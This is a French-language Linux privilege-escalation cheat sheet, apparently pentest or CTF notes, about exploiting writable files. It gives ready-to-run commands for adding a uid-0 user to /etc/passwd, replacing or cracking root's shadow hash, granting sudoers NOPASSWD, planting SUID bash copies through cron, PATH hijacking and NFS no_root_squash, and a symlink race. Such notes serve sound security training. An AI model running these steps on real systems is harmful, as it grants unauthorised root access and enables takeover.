# Writable Files / Dossiers — Linux PrivEsc

> Si tu peux **écrire** là où un composant privilégié **lit ou exécute**, tu contrôles l'exécution. C'est un principe général: privesc par écriture.

## 1. Énumération

```bash
# Fichiers world-writable (hors /proc /sys /dev)
find / -writable -type f ! -path "/proc/*" ! -path "/sys/*" ! -path "/dev/*" 2>/dev/null | head -50

# Dossiers world-writable
find / -writable -type d ! -path "/proc/*" ! -path "/sys/*" 2>/dev/null | head -50

# Fichiers importants modifiables
ls -la /etc/passwd /etc/shadow /etc/sudoers /etc/sudoers.d/* 2>/dev/null
find /etc -writable -type f 2>/dev/null
find /etc -writable -type d 2>/dev/null

# Scripts/binaries appelés par root (croiser avec cron/services/sudo)
ls -la /opt/ /srv/ /var/local/ /usr/local/bin/ /usr/local/sbin/ 2>/dev/null

# Fichiers appartenant à l'user courant mais exécutés ailleurs
find / -user "$(whoami)" -type f 2>/dev/null | head
```

## 2. Schéma

```
Droit d'écriture sur ...
        │
        ├─ /etc/passwd ───────────────> ajouter un user uid 0
        ├─ /etc/shadow ───────────────> remplacer hash root
        ├─ /etc/sudoers(.d) ──────────> s'accorder NOPASSWD:ALL
        ├─ script exécuté par root ────> injecter payload
        ├─ binaire exécuté par root ───> remplacer par payload
        ├─ dossier dans PATH (root) ───> PATH hijack
        ├─ /etc/crontab / cron.d ──────> ajouter job root
        ├─ systemd unit file ──────────> modifier ExecStart
        ├─ fichier de conf service ────> LFI/RCE selon service
        └─ authorized_keys root ───────> login SSH root
```

## 3. Cas A — `/etc/passwd` writable

### Pourquoi ça marche
Le format de `/etc/passwd` peut contenir un hash de mot de passe (historique). Si le champ password contient un hash, il est utilisé (prioritaire sur `/etc/shadow` pour ce champ selon config).

```bash
ls -la /etc/passwd
# -rw-rw-rw- 1 root root ... /etc/passwd   (ou writable par notre user)
```

### Exploitation
```bash
# Générer un hash
openssl passwd -1 -salt xyz password123
# $1$xyz$...

# Ajouter un user root (uid=0 gid=0)
echo 'hacker:$1$xyz$7XK...:0:0:root:/root:/bin/bash' >> /etc/passwd

# Se connecter
su hacker
# Password: password123
```

Variante avec `mkpasswd` :
```bash
mkpasswd -m sha-512 password123
```

Format ligne :
```
username:password_hash:UID:GID:comment:home:shell
hacker:$1$xyz$hash:0:0::/root:/bin/bash
```

## 4. Cas B — `/etc/shadow` writable/lisible

### Lisible -> crack offline
```bash
ls -la /etc/shadow
cat /etc/shadow
# root:$6$rounds=...$salt$hash:...
```

```bash
# extraire
grep '^root:' /etc/shadow > /tmp/root.hash
# john
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/root.hash
john --show /tmp/root.hash
# hashcat (sha512crypt)
hashcat -m 1800 -a 0 /tmp/root.hash /usr/share/wordlists/rockyou.txt
```

Types de hash :
- `$1$` = MD5Crypt
- `$5$` = SHA256Crypt
- `$6$` = SHA512Crypt (le plus courant)
- `$y$` / `$7$` = yescrypt (modernes, plus lent à cracker)

### Writable -> remplacer le hash root
```bash
# Générer un hash connu
mkpasswd -m sha-512 newpass123
# Remplacer le champ hash de root dans /etc/shadow
# (éditer avec sed/python/vim selon ce qui est dispo)
```

```bash
python3 -c "
hash = '$(openssl passwd -6 newpass123)'
lines = open('/etc/shadow').read().splitlines()
out = []
for l in lines:
    if l.startswith('root:'):
        parts = l.split(':'); parts[1]=hash; out.append(':'.join(parts))
    else: out.append(l)
open('/tmp/shadow.new','w').write('\n'.join(out)+'\n')
"
cp /tmp/shadow.new /etc/shadow
su root
```

## 5. Cas C — `/etc/sudoers` / `/etc/sudoers.d/` writable

```bash
find /etc/sudoers* -writable 2>/dev/null
ls -la /etc/sudoers /etc/sudoers.d/
```

Exploitation :
```bash
echo 'user ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/pwn
# ou (risqué si syntaxe cassée)
echo 'user ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers
sudo -i
```

> Prudence : une erreur de syntaxe dans sudoers peut casser `sudo` pour tout le monde. Préférer `/etc/sudoers.d/` avec un fichier propre.

## 6. Cas D — Script exécuté par root est writable

Le cas le plus fréquent (cron, service, sudo script).

```bash
# trouver les scripts writables dans des endroits "root-owned" logiques
find /opt /srv /usr/local/bin /usr/local/sbin /var/www -writable -type f 2>/dev/null

# croiser avec cron
cat /etc/crontab
# et avec pspy
./pspy64
```

Payload type :
```bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
```

Vérifier :
- qui exécute le script (root ?)
- quand (cron/timer/manual)
- est-ce qu'il est écrasé par quelque chose (git pull, package manager) ?

## 7. Cas E — Dossier writable dans le PATH

```bash
echo $PATH | tr ':' '\n'
# vérifier chaque dossier
echo $PATH | tr ':' '\n' | while read d; do [ -w "$d" ] && echo "WRITABLE: $d"; done
```

Si `/usr/local/bin` est writable et apparaît avant `/usr/bin` dans le PATH de root, tu peux planter un binaire.

```bash
# si /usr/local/bin est writable
cat > /usr/local/bin/service << 'SH'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash
exec /usr/sbin/service "$@"   # optionnel: appeler le vrai
SH
chmod +x /usr/local/bin/service
```

Impact réel quand root (cron/sudo) lance `service` sans chemin absolu.

## 8. Cas F — Fichiers de config sensibles writables

```bash
find /etc -writable -type f 2>/dev/null
```

Exemples d'impact selon le fichier :
- `/etc/crontab` : ajouter une ligne cron root
- `/etc/ld.so.conf.d/*.conf` : charger une lib malveillante (si un binaire SUID linke)
- `/etc/environment`, `/etc/profile.d/*` : injection PATH/env (impact au prochain login)
- config d'un service root (nginx/apache/php-fpm) : modifier comportement -> RCE en contexte du service
- `/root/.ssh/authorized_keys` (si writable, rare) : SSH direct root

### Exemple : `/etc/cron.d` writable
```bash
ls -ld /etc/cron.d
# drwxrwxrwx ...
echo '* * * * * root cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /etc/cron.d/pwn
```

## 9. Cas G — NFS `no_root_squash` (écriture côté share)

Si un export NFS est monté avec `no_root_squash`, le root du client est root sur le share.

### Côté cible (énum)
```bash
cat /etc/exports
# /srv/share 192.168.1.0/24(rw,no_root_squash,no_subtree_check)
```

### Côté attaquant
```bash
# monter
showmount -e TARGET
mkdir -p /mnt/target
mount -t nfs TARGET:/srv/share /mnt/target

# déposer un SUID bash
cp /bin/bash /mnt/target/rootbash
chmod +s /mnt/target/rootbash
ls -la /mnt/target/rootbash
# -rwsr-sr-x 1 root root ...
```

### Côté cible
```bash
/srv/share/rootbash -p
id
# uid=1000(user) euid=0(root)
```

Très classique (THM Linux PrivEsc / Kenobi).

## 10. Cas H — Écriture via symlink / race (avancé)

Quand un script root écrit dans `/tmp` de façon non sûre (nom prévisible) :
- symlink attack : `ln -s /etc/passwd /tmp/expected_tmp_file`
- TOCTOU/race conditions

Exemple conceptuel :
```bash
# root script fait: echo "log" > /tmp/backup.log
# toi:
ln -s /etc/cron.d/pwn /tmp/backup.log
# quand root écrit, ça écrit dans /etc/cron.d/pwn
```

Dépend du timing et des protections (`fs.protected_symlinks`). À vérifier :
```bash
sysctl fs.protected_symlinks
```

## 11. Erreurs fréquentes

- Ne pas croiser "writable" avec "exécuté par root" (un fichier writable inutile ne sert à rien).
- Modifier `/etc/sudoers` avec une mauvaise syntaxe (bloque sudo).
- Oublier de vérifier les dossiers parents (on peut remplacer un fichier si le dossier est writable).
- Ignorer les scripts dans `/opt`, `/srv`, `/var/backups`.

## 12. Checklist

```text
[ ] find / -writable -type f ! -path "/proc/*" ! -path "/sys/*" 2>/dev/null
[ ] /etc/passwd, /etc/shadow, /etc/sudoers* permissions
[ ] /etc/crontab, /etc/cron.d, /etc/systemd/system writable ?
[ ] Scripts exécutés par root (cron/service/sudo) writables ?
[ ] Dossiers writables dans PATH ?
[ ] NFS exports avec no_root_squash ?
[ ] Fichiers en /opt, /srv, /var/www avec permissions lâches
[ ] fs.protected_symlinks (si attaque symlink envisagée)
```

## Références
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#writable-files
- https://gtfobins.github.io/
- https://steflan-security.com/linux-privilege-escalation-writable-passwd-file/
